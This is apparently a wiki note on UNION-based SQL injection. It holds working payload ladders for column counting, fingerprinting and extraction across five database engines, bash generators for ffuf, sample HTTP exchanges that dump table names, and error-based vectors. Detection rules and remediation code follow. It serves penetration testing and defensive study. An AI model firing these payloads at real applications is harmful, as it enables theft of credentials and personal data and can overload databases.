# SQLi Union Payloads

`UNION`-based SQL injection appends a second `SELECT` to an existing query so the database returns attacker-chosen rows through the application's normal output path, and this note collects the column-counting, type-matching and extraction payloads that make that work on MySQL, PostgreSQL, Microsoft SQL Server, Oracle and SQLite.

> [!warning] Authorized use only
> Every payload below modifies a live query against a real database. Run them only against systems you own or have explicit written authorization to test. `ORDER BY 31337`, `BENCHMARK(1000000,…)` and the wide `NULL` ladders in this note generate heavy load and noisy error logs; on a production target they are disruptive, and unauthorized use is a criminal offence in most jurisdictions.

---

## Overview

A union payload has to satisfy three constraints before it returns anything, and each constraint is a separate testing step:

1. **Arity.** `UNION` requires both branches to project the same number of columns. Get it wrong and the DBMS raises an arity error rather than returning data.
2. **Type compatibility.** Each column position must accept the value you put there. A `SELECT` that returns a string into an `INT` column fails on PostgreSQL, Oracle and MSSQL; MySQL and SQLite are far more permissive because of implicit coercion.
3. **Reflection.** Even a syntactically perfect union is useless if the application only prints column 2 and 5. You need to know which positions actually reach the page.

The payload ladders in this note exist because all three are usually discovered by brute force. The classic sequence is `ORDER BY n` to find arity, then `UNION SELECT NULL,NULL,…` to confirm it, then a marker string in each position to find which are reflected, then real extraction.

This note is DBMS-agnostic reference material. For the guided MySQL walkthrough against the course lab application, see [[Error-based-Basic-Injection]] and [[Using-information_schema-for-SQL-Injection]]; for what to do when *nothing* is reflected, see [[SQLi-Blind-Payloads]].

---

## How It Works

### Why `ORDER BY` counts columns

`ORDER BY <integer>` sorts by ordinal position rather than by name. `ORDER BY 4` is valid only if the result set has at least four columns, so the ordinal at which the query flips from "works" to "error" is the column count. This is preferred over guessing `UNION` arity directly because a failing `ORDER BY` usually produces a *distinguishable* response (error, blank page, different length) without needing type compatibility.

MySQL 8.0 removed support for `ORDER BY` on an ordinal that exceeds the select list in some contexts and the error text differs by version, so confirm the flip point with a second technique before trusting it.

### Why `NULL` is the universal placeholder

`NULL` is assignable to every column type on every engine covered here, so `UNION SELECT NULL,NULL,NULL` isolates the arity question from the type question. Once the arity is confirmed, replace one `NULL` at a time with a string literal to find a text-capable column.

### Why `UNION ALL` rather than `UNION`

`UNION` performs an implicit `DISTINCT`, which costs a sort and can silently drop your injected row if it happens to collide with an existing one. `UNION ALL` skips deduplication — faster, and it guarantees your row survives. Most generated payload lists therefore prefer `UNION ALL`.

---

## Finding It

### Step 1 — arity by `ORDER BY`

Moved verbatim from the original payload list, this is the ladder to feed a fuzzer. The three blocks are the bare, `--`-terminated and `#`-terminated variants:

```sql
1' ORDER BY 1--+
1' ORDER BY 2--+
1' ORDER BY 3--+

1' ORDER BY 1,2--+
1' ORDER BY 1,2,3--+

1' GROUP BY 1,2,--+
1' GROUP BY 1,2,3--+
' GROUP BY columnnames having 1=1 --
```

```sql
 ORDER BY 1--
 ORDER BY 2--
 ORDER BY 3--
 ORDER BY 4--
 ORDER BY 5--
 ORDER BY 6--
 ORDER BY 7--
 ORDER BY 8--
 ORDER BY 9--
 ORDER BY 10--
 ORDER BY 11--
 ORDER BY 12--
 ORDER BY 13--
 ORDER BY 14--
 ORDER BY 15--
 ORDER BY 16--
 ORDER BY 17--
 ORDER BY 18--
 ORDER BY 19--
 ORDER BY 20--
 ORDER BY 21--
 ORDER BY 22--
 ORDER BY 23--
 ORDER BY 24--
 ORDER BY 25--
 ORDER BY 26--
 ORDER BY 27--
 ORDER BY 28--
 ORDER BY 29--
 ORDER BY 30--
 ORDER BY 31337--
```

The `#` and bare variants are identical with `#` or nothing in place of `--`:

```sql
 ORDER BY 1#
 ORDER BY 2#
 ORDER BY 3#
 ORDER BY 30#
 ORDER BY 31337#
 ORDER BY 1
 ORDER BY 2
 ORDER BY 3
 ORDER BY 30
 ORDER BY 31337
```

`ORDER BY 31337` is a deliberate sentinel: it must *always* fail. If it succeeds, the parameter is not reaching an `ORDER BY` at all and your "flip point" was noise.

Rather than pasting 96 lines into a fuzzer by hand, generate them:

```bash
for i in $(seq 1 30) 31337; do
  for c in '--' '#' ''; do
    printf ' ORDER BY %s%s\n' "$i" "$c"
  done
done > orderby.txt

ffuf -u 'https://target.example/item?id=1FUZZ' -w orderby.txt \
     -mode clusterbomb -fs 4242 -H 'Cookie: session=…'
```

Match on response *size* (`-fs`/`-ms`) rather than status, because most applications return HTTP 200 with a generic error body.

### Step 2 — confirm arity with `NULL`

```sql
 UNION ALL SELECT NULL--
 UNION ALL SELECT NULL,NULL--
 UNION ALL SELECT NULL,NULL,NULL--
 UNION ALL SELECT NULL,NULL,NULL,NULL--
 UNION ALL SELECT NULL,NULL,NULL,NULL,NULL--
```

Extend to the width found in step 1. Generate the full ladder:

```bash
for n in $(seq 1 30); do
  cols=$(python3 -c "print(','.join(['NULL']*$n))")
  for c in '--' '#' ''; do
    printf ' UNION ALL SELECT %s%s\n' "$cols" "$c"
  done
done
```

On Oracle every `SELECT` needs a `FROM`, so the ladder becomes `UNION ALL SELECT NULL,NULL FROM DUAL--`.

### Step 3 — find the reflected positions

The original list uses an ordinal ladder and a split-string marker. The ordinal ladder tells you which *number* appears on the page:

```sql
-1' UNION SELECT 1,2,3--+
 UNION ALL SELECT 1--
 UNION ALL SELECT 1,2--
 UNION ALL SELECT 1,2,3--
 UNION ALL SELECT 1,2,3,4--
 UNION ALL SELECT 1,2,3,4,5--
```

The `-1` (or any value that matches no row) matters: if the original query still returns rows, your injected row may be buried below them or discarded by a `LIMIT 1`.

The split-string marker is designed to survive naive WAF signatures that look for the literal token `INJECTXXX`, by building it from concatenated fragments:

```sql
 UNION ALL SELECT 'INJ'||'ECT'||'XXX'
 UNION ALL SELECT 'INJ'||'ECT'||'XXX',2
 UNION ALL SELECT 'INJ'||'ECT'||'XXX',2,3
 UNION ALL SELECT 'INJ'||'ECT'||'XXX',2,3,4
 UNION ALL SELECT 'INJ'||'ECT'||'XXX',2,3,4,5
```

Each of those has `--` and `#` variants and continues to 30 columns in the original list. Regenerate the whole family with:

```bash
for n in $(seq 1 30); do
  rest=$(python3 -c "print(''.join(',%d'%i for i in range(2,$n+1)))")
  for c in '' '--' '#'; do
    printf " UNION ALL SELECT 'INJ'||'ECT'||'XXX'%s%s\n" "$rest" "$c"
  done
done
```

> [!important] `||` is not portable
> `||` is the SQL-standard concatenation operator and works on PostgreSQL, Oracle and SQLite. On **MySQL** `||` means logical OR unless `sql_mode` includes `PIPES_AS_CONCAT`, so `'INJ'||'ECT'||'XXX'` evaluates to `0`, not a string. Use `CONCAT('INJ','ECT','XXX')` on MySQL and `'INJ'+'ECT'+'XXX'` on MSSQL. This single difference is why a copy-pasted union list "mysteriously fails" on half of all targets.

---

## Exploitation

### Type matching per position

Once arity is known, probe each position for a text-capable column by substituting a literal:

```sql
-1' UNION ALL SELECT 'a',NULL,NULL--
-1' UNION ALL SELECT NULL,'a',NULL--
-1' UNION ALL SELECT NULL,NULL,'a'--
```

Whichever variant does not error is a usable output slot. On MySQL and SQLite almost everything is usable because of implicit conversion; on PostgreSQL you will often need an explicit cast such as `NULL::text` or `version()::text`.

### Fingerprinting through the union

The original list embeds identity functions directly in the union so that one request both proves the union works and identifies the engine:

```sql
 UNION ALL SELECT USER()--
 UNION ALL SELECT @@VERSION,USER()--
 UNION SELECT @@VERSION,SLEEP(5),USER(),BENCHMARK(1000000,MD5('A')),5,6,7,8,9#
 UNION ALL SELECT @@VERSION,USER(),SLEEP(5),BENCHMARK(1000000,MD5('A')),NULL,NULL--
```

`@@VERSION`, `SLEEP()` and `BENCHMARK()` are MySQL/MariaDB (and `@@VERSION` also MSSQL); `USER()` exists on MySQL and PostgreSQL. Combining a version read with a timing side effect means the payload still tells you something when output is suppressed. `BENCHMARK(count,expr)` always returns `0` and executes `expr` exactly `count` times — that is why it is safe to place inside a `SELECT` list, and why it doubles as a CPU-burn timing oracle. See [[SQLi-DBMS-Fingerprinting]] for the full identification matrix and [[SQLi-Blind-Payloads]] for the timing side of this.

The full ladders in the original file extend these to 30 columns. Regenerate:

```bash
for n in $(seq 5 30); do
  tail=$(python3 -c "print(''.join(',NULL' for _ in range($n-4)))")
  printf " UNION ALL SELECT @@VERSION,USER(),SLEEP(5),BENCHMARK(1000000,MD5('A'))%s--\n" "$tail"
done
```

### Extraction — one row at a time

The naive form returns a single value per request:

```sql
-1' UNION ALL SELECT NULL,table_name,NULL FROM information_schema.tables LIMIT 1 OFFSET 0--
-1' UNION ALL SELECT NULL,table_name,NULL FROM information_schema.tables LIMIT 1 OFFSET 1--
```

### Extraction — aggregate into one cell

Far more efficient, and the difference between 400 requests and 4. Each engine spells it differently:

| DBMS | Aggregate concatenation |
| --- | --- |
| MySQL / MariaDB | `GROUP_CONCAT(table_name SEPARATOR ',')` (truncated at `group_concat_max_len`, default 1024) |
| PostgreSQL | `string_agg(table_name, ',')` |
| MSSQL 2017+ | `STRING_AGG(name, ',')` |
| MSSQL (older) | `(SELECT name + ',' FROM sys.tables FOR XML PATH(''))` |
| Oracle | `LISTAGG(table_name, ',') WITHIN GROUP (ORDER BY table_name)` |
| SQLite | `group_concat(name, ',')` |

Complete exchanges — MySQL:

```http
GET /item?id=-1'%20UNION%20ALL%20SELECT%20NULL,GROUP_CONCAT(table_name),NULL%20FROM%20information_schema.tables%20WHERE%20table_schema=database()--%20 HTTP/1.1
Host: target.example
Cookie: session=8f3a…
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 1184

<h2>users,orders,sessions,audit_log,password_reset</h2>
```

PostgreSQL, with the cast that PostgreSQL's stricter typing requires:

```http
GET /item?id=-1'%20UNION%20ALL%20SELECT%20NULL,string_agg(tablename,',')::text,NULL%20FROM%20pg_tables%20WHERE%20schemaname='public'--%20 HTTP/1.1
Host: target.example
```

Oracle, where `FROM DUAL` is mandatory for constant selects but not here because we are already selecting from a real table:

```http
GET /item?id=-1'%20UNION%20ALL%20SELECT%20NULL,LISTAGG(table_name,',')%20WITHIN%20GROUP%20(ORDER%20BY%20table_name),NULL%20FROM%20all_tables--%20 HTTP/1.1
Host: target.example
```

The full information-schema query set for MySQL is in [[Using-information_schema-for-SQL-Injection]].

### A note on the malformed MSSQL ladder in the original list

The original file contains several hundred lines of the form:

```sql
 AND 5650=CONVERT(INT,(UNION ALL SELECTCHAR(88)))--
 AND 5650=CONVERT(INT,(UNION ALL SELECTCHAR(88)+CHAR(88)))--
```

These are **not valid T-SQL**. `SELECTCHAR` is missing a space, and a bare `UNION ALL SELECT` cannot appear as the first thing inside a scalar subquery. They appear to be a corrupted rendering of sqlmap's error-based MSSQL vector. The working form is:

```sql
 AND 5650=CONVERT(INT,(SELECT CHAR(73)+CHAR(78)+CHAR(74)+CHAR(69)+CHAR(67)+CHAR(84)))--
 AND 5650=CONVERT(INT,(SELECT CHAR(113)+CHAR(106)+CHAR(122)+CHAR(106)+CHAR(113)+(SELECT (CASE WHEN (5650=5650) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(112)+CHAR(106)+CHAR(107)+CHAR(113)))
```

This is an *error-based* rather than union-based vector: converting a string to `INT` fails and MSSQL helpfully includes the offending string in the error message. The PostgreSQL and MySQL equivalents from the same list:

```sql
 AND 3516=CAST((CHR(113)||CHR(106)||CHR(122)||CHR(106)||CHR(113))||(SELECT (CASE WHEN (3516=3516) THEN 1 ELSE 0 END))::text||(CHR(113)||CHR(112)||CHR(106)||CHR(107)||CHR(113)) AS NUMERIC)
 AND (SELECT 4523 FROM(SELECT COUNT(*),CONCAT(0x716a7a6a71,(SELECT (ELT(4523=4523,1))),0x71706a6b71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.CHARACTER_SETS GROUP BY x)a)
```

The `CHAR(113)…CHAR(113)` wrappers are delimiters so a scraper can find the payload's output inside an arbitrary error string. The MySQL one is the `FLOOR(RAND(0)*2)` duplicate-key trick covered in [[Double-Query-Injection(DQI)]].

### Other column-count tricks from the original list

Three further arity probes, moved verbatim:

```sql
' UNION SELECT sum(columnname ) from tablename --
-1 UNION SELECT 1 INTO @,@
-1 UNION SELECT 1 INTO @,@,@
1 AND (SELECT * FROM Users) = 1
```

`SELECT ... INTO @a,@b` assigns each selected column to a MySQL user variable, and MySQL raises
`ERROR 1222` when the count of variables does not match the count of columns. It therefore counts
columns exactly like `ORDER BY` but through a different code path, which matters when `ORDER BY` is
filtered or when the injection point is not in a position where `ORDER BY` is reachable.

`1 AND (SELECT * FROM Users) = 1` uses a different rule: a scalar comparison requires a
single-column subquery, so this errors unless `Users` has exactly one column. Combined with
`(SELECT * FROM Users)` variants it both confirms a table name and probes its width — and because
it names a table directly, it doubles as a check that `Users` exists at all.

`' UNION SELECT sum(columnname ) from tablename --` is a template rather than a payload: substitute
a guessed column and table, and a successful `SUM()` confirms both the name and that the column is
numeric.

---

---

## Impact

| Aspect | Detail |
| --- | --- |
| Confidentiality | Full read of every table the database user can reach, including credential hashes, tokens and PII. Aggregate concatenation makes bulk extraction cheap. |
| Integrity | Union payloads themselves only read. However, a parameter that accepts `UNION` almost always accepts stacked or nested statements too, depending on the driver. |
| Availability | `ORDER BY 31337` sentinels and wide `NULL` ladders are cheap, but `BENCHMARK(1000000,MD5('A'))` chains are deliberately CPU-heavy and will degrade a shared database. |
| Lateral movement | `USER()` / `CURRENT_USER` disclosure identifies whether the app runs as a high-privilege account, gating file read/write (see [[Dumping-Data-Injection]]) and OS command execution. |
| Detectability | High. Union payloads are the single most heavily signatured SQLi family in every WAF ruleset; see [[SQLi-WAF-Bypass-Payloads]]. |

---

## Detection

**In application logs.** Union attempts leave characteristic parameter values. Because a union needs the literal keyword, a case-insensitive regex over decoded query strings and POST bodies catches the overwhelming majority:

```bash
grep -Ei 'union[[:space:]/*+()]+(all[[:space:]/*+()]+)?select' access.log
grep -Ei 'order[[:space:]/*+]+by[[:space:]]+[0-9]{1,5}' access.log
```

Decode first — `%55NION` and `+UNION+ALL+SELECT+` will not match a raw-log grep. A quick decoder:

```bash
python3 - <<'PY' < access.log
import sys, urllib.parse, re
pat = re.compile(r'union\s*(all\s*)?select', re.I)
for line in sys.stdin:
    d = urllib.parse.unquote_plus(line)
    if pat.search(d):
        print(d, end='')
PY
```

**In database logs.** The high-signal indicator is not the keyword but the *shape*: a query whose select list suddenly contains a long run of `NULL` literals, or an `ORDER BY` on an ordinal far larger than the table width.

- MySQL: enable the general query log or, better, `performance_schema.events_statements_history_long` and alert on `DIGEST_TEXT` values containing `union all select ?, ?, ?`.
- PostgreSQL: `log_statement = 'all'` plus `pg_stat_statements`; alert on new normalized query fingerprints appearing from the application user.
- MSSQL: Extended Events session on `sql_statement_completed` filtered for `UNION`.
- Oracle: unified auditing policy on the application schema.

**Error-rate signal.** Arity brute-forcing produces a burst of failed queries from one client in a short window — dozens of `ERROR 1222 (21000): The used SELECT statements have a different number of columns` on MySQL, `ORA-01789`, or MSSQL error 205. Alerting on *the rate of SQL syntax and arity errors per source IP* detects union probing far more reliably than payload signatures, and it cannot be evaded by encoding.

**Canary rows.** Insert a row into a lookup table that no legitimate query returns and alert if its value ever appears in an HTTP response. Union extraction that dumps whole tables will pull it.

---

## Remediation

**Parameterize.** Union injection requires that attacker input reach the SQL parser as *syntax*. Prepared statements with bound parameters send the query text and the values over separate protocol paths, so a bound value can never introduce a `UNION` clause:

```php
<?php
// Vulnerable — the classic pattern this whole note attacks.
$sql = "SELECT id, title, body FROM articles WHERE id = " . $_GET['id'];

// Fixed — PDO with emulation disabled so real server-side prepares are used.
$pdo = new PDO($dsn, $user, $pass, [
    PDO::ATTR_EMULATE_PREPARES   => false,
    PDO::ATTR_ERRMODE            => PDO::ERRMODE_EXCEPTION,
]);
$stmt = $pdo->prepare('SELECT id, title, body FROM articles WHERE id = ?');
$stmt->execute([$_GET['id']]);
```

`ATTR_EMULATE_PREPARES => false` matters: with emulation on, PDO interpolates client-side, which is safer than concatenation but reintroduces charset-dependent edge cases.

**Allow-list the parts that cannot be bound.** `ORDER BY` column names, table names and `ASC`/`DESC` are identifiers, not values, and cannot be parameterized. Map user input to a fixed set instead:

```python
SORTABLE = {"created": "created_at", "title": "title", "views": "view_count"}
column = SORTABLE.get(request.args.get("sort", "created"), "created_at")
direction = "DESC" if request.args.get("dir") == "desc" else "ASC"
cur.execute(f"SELECT id, title FROM articles ORDER BY {column} {direction} LIMIT %s", (limit,))
```

The f-string is safe here only because `column` and `direction` can only ever hold values from the code's own literals.

**Least privilege.** The application's database account should own no tables and hold only the `SELECT`/`INSERT`/`UPDATE` it needs on the specific tables it needs. Revoke access to `information_schema`-equivalent metadata where the engine allows it, and never grant `FILE` (MySQL), `pg_read_server_files` (PostgreSQL) or `xp_cmdshell` rights (MSSQL) to an application account. This does not stop union injection but it caps the blast radius at the data the app already displays.

**Cap result exposure.** `group_concat_max_len` on MySQL defaults to 1024 bytes; leaving it low limits how much an aggregate union can exfiltrate per request. This is a speed bump, not a control.

**Suppress error detail in production.** Arity errors are the oracle that makes `ORDER BY` counting cheap. A generic error page slows the attacker measurably. Combine with the error-rate alerting above so that suppressing the message does not also blind you.

**Do not rely on a WAF.** See [[SQLi-WAF-Bypass-Payloads]] for why keyword filtering fails.

---

## References

- MySQL 8.4 Reference Manual — [UNION Clause](https://dev.mysql.com/doc/refman/8.4/en/union.html) and [Information Functions](https://dev.mysql.com/doc/refman/8.4/en/information-functions.html) (`BENCHMARK()` returns `0` and executes its expression exactly `count` times).
- PostgreSQL Documentation — [Combining Queries (UNION, INTERSECT, EXCEPT)](https://www.postgresql.org/docs/current/queries-union.html) and [Aggregate Functions](https://www.postgresql.org/docs/current/functions-aggregate.html) for `string_agg`.
- Microsoft Learn — [SET OPERATORS - UNION (Transact-SQL)](https://learn.microsoft.com/en-us/sql/t-sql/language-elements/set-operators-union-transact-sql) and [STRING_AGG](https://learn.microsoft.com/en-us/sql/t-sql/functions/string-agg-transact-sql).
- Oracle Database SQL Language Reference — [The UNION \[ALL\], INTERSECT, MINUS Operators](https://docs.oracle.com/en/database/oracle/oracle-database/19/sqlrf/The-UNION-ALL-INTERSECT-MINUS-Operators.html) and [LISTAGG](https://docs.oracle.com/en/database/oracle/oracle-database/19/sqlrf/LISTAGG.html).
- SQLite — [Query Language: compound-select-stmt](https://www.sqlite.org/lang_select.html#compound_select_statements).
- OWASP Web Security Testing Guide — [WSTG-INPV-05: Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection).
- OWASP — [SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html).

---

## Related
- [[SQL-Injection-Payload-List]] — the parent payload hub this note was split out of, and the index to the other three payload notes.
- [[SQLi-Blind-Payloads]] — what to do when the union succeeds but nothing is reflected on the page.
- [[SQLi-DBMS-Fingerprinting]] — identify the engine first so you pick the right concatenation operator and metadata tables.
- [[SQLi-WAF-Bypass-Payloads]] — obfuscation for when the literal `UNION SELECT` is blocked in transit.
- [[Using-information_schema-for-SQL-Injection]] — the MySQL metadata queries these union payloads are built to carry.
- [[Error-based-Basic-Injection]] — the guided MySQL lab that walks `ORDER BY` counting and `UNION ALL` extraction end to end.
- [[Double-Query-Injection(DQI)]] — the `FLOOR(RAND(0)*2)` duplicate-key error vector referenced in the malformed-ladder section.
- [[Dumping-Data-Injection]] — escalating a union read into file read and write via `LOAD_FILE` and `INTO OUTFILE`.
- [[Sqlmap]] — the automation that generates ladders like these; not installed in this environment.
- [[SQL-Injection(SQLi)]] — parent concept note defining the vulnerability class.
